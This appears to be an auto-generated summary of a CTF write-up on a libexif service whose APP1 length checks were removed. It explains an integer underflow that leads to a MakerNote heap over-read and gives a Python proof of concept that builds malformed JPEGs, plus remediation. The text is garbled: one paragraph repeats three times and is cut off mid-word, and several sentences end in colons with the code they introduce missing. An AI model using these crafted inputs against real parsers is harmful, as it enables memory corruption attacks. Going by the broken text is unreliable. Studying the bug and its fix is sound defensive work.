# VULN#001 — metadata service (libexif, :)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-990F66A3A1AF5EF4`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: vuln-research/vuln001-libexif.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln001-libexif.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Solved. The service replies status: confirmed followed by the flag; the flag was handed to the user for manual submission and is redacted here: <REDACTED_FLAG>.

## Concept

In exif_data_load_data(), the two validation checks performed right after reading the APP1 segment length have been removed: Without them, the following computation underflows: The *declared* EXIF block size therefore becomes much larger than the actual frame. The decisive detail: interpret_maker_note(data, d, fullds) receives the value before the cap (0xFFFFFFFF), not ds. The MakerNote parsers (Olympus, which handles the Nikon V2 flavour) then validate their internal offsets against this huge size and read past the buffer. The service-side validator, for its part, compares offsets against ds (the declared size) rather than the real frame length: an offset that is "in bounds" for it is out o

## Objective

Reproduce the documented solution for VULN#001 — metadata service (libexif, :) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Protocol
- The vulnerability
- The vulnerability (command 2)
- PoC

## Tools

python, file

## Phases

### analysis: Protocol

Possible replies (single line, except on success):

**Expected:** [4-byte big-endian = length N] + [N bytes: the file (JPEG)]

### analysis: The vulnerability

In exif_data_load_data(), the two validation checks performed right after reading the APP1 segment length have been removed: Without them, the following computation underflows: The *declared* EXIF block size therefore becomes much larger than the actual frame. The decisive detail: interpret_maker_note(data, d, fullds) receives the value before the cap (0xFFFFFFFF), not ds. The MakerNote parsers (Olympus, which handles the Nikon V2 flavour) then validate their internal offsets against this huge s

```c
/* present upstream, missing in the provided tree */
if (len > ds) return;   /* APP1 length > available data */
if (len < 2)  return;   /* APP1 length too small     */
```

### analysis: The vulnerability (command 2)

In exif_data_load_data(), the two validation checks performed right after reading the APP1 segment length have been removed: Without them, the following computation underflows: The *declared* EXIF block size therefore becomes much larger than the actual frame. The decisive detail: interpret_maker_note(data, d, fullds) receives the value before the cap (0xFFFFFFFF), not ds. The MakerNote parsers (Olympus, which handles the Nikon V2 flavour) then validate their internal offsets against this huge s

```c
ds = len - 2;   /* len = 1 => ds = 0xFFFFFFFF, later capped to 0xfffe */
```

### analysis: PoC

Minimal JPEG (ImageMagick) + APP1 declaring len = 1 + a Nikon V2 MakerNote whose internal offset is 4096 (larger than the real ~358-byte frame, smaller than 65534). Notes: 0x8769 = pointer to the Exif sub-IFD; 0x927c = MakerNote tag (format 7 = undefined). 4096 triggers (> frame, <= ds); 65500 stays insufficient (validator bound).

```python
import struct, subprocess

J = subprocess.run(["convert", "-size", "8x8", "xc:blue", "jpg:-"],
                   capture_output=True).stdout

def frame(tiff):
    return J[:2] + b"\xff\xe1" + struct.pack(">H", 1) + b"Exif\x00\x00" + tiff + J[2:]

def mk(X):
    # Nikon V2 MakerNote: signature + 3 bytes + TIFF "II" + internal offset (LE32)
    blob = b"Nikon\x00\x02" + b"\x00\x00\x00" + b"II" + b"\x00\x00" + struct.pack("<I", X)
    ifd0    = struct.pack("<H", 1) + struct.pack("<HHI", 0x8769, 4, 1) + struct.pack("<I", 26) + struct.pack("<I", 0)
    exififd = struct.pack("<H", 1) + struct.pack("<HHI", 0x927c, 7, len(blob)) + struct.pack("<I", 44) + struct.pack("<I", 0)
    tiff = b"II*\x00" + struct.pack("<I", 8) + ifd0 + exififd
    tiff = tiff.ljust(44, b"\x00") + blob
    return frame(tiff)

for X in (4096, 32768, 65500):
    open(f"n_{X}.bin", "wb").write(mk(X))
    print("n", X, len(mk(X)))
```

### analysis: Remediation

Restore the two checks after reading the APP1 length: Validate internal offsets (MakerNote, sub-IFDs) against the real buffer size, never against the declared size. Pass the capped value (ds) — not fullds — to the MakerNote parsers. Fuzz/analyze under ASan/UBSan: the bug surfaces immediately (heap-buffer-overflow inside the Olympus parser).

```c
if (len > ds) return;
if (len < 2)  return;
```

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `vuln-research/vuln001-libexif.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln001-libexif.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
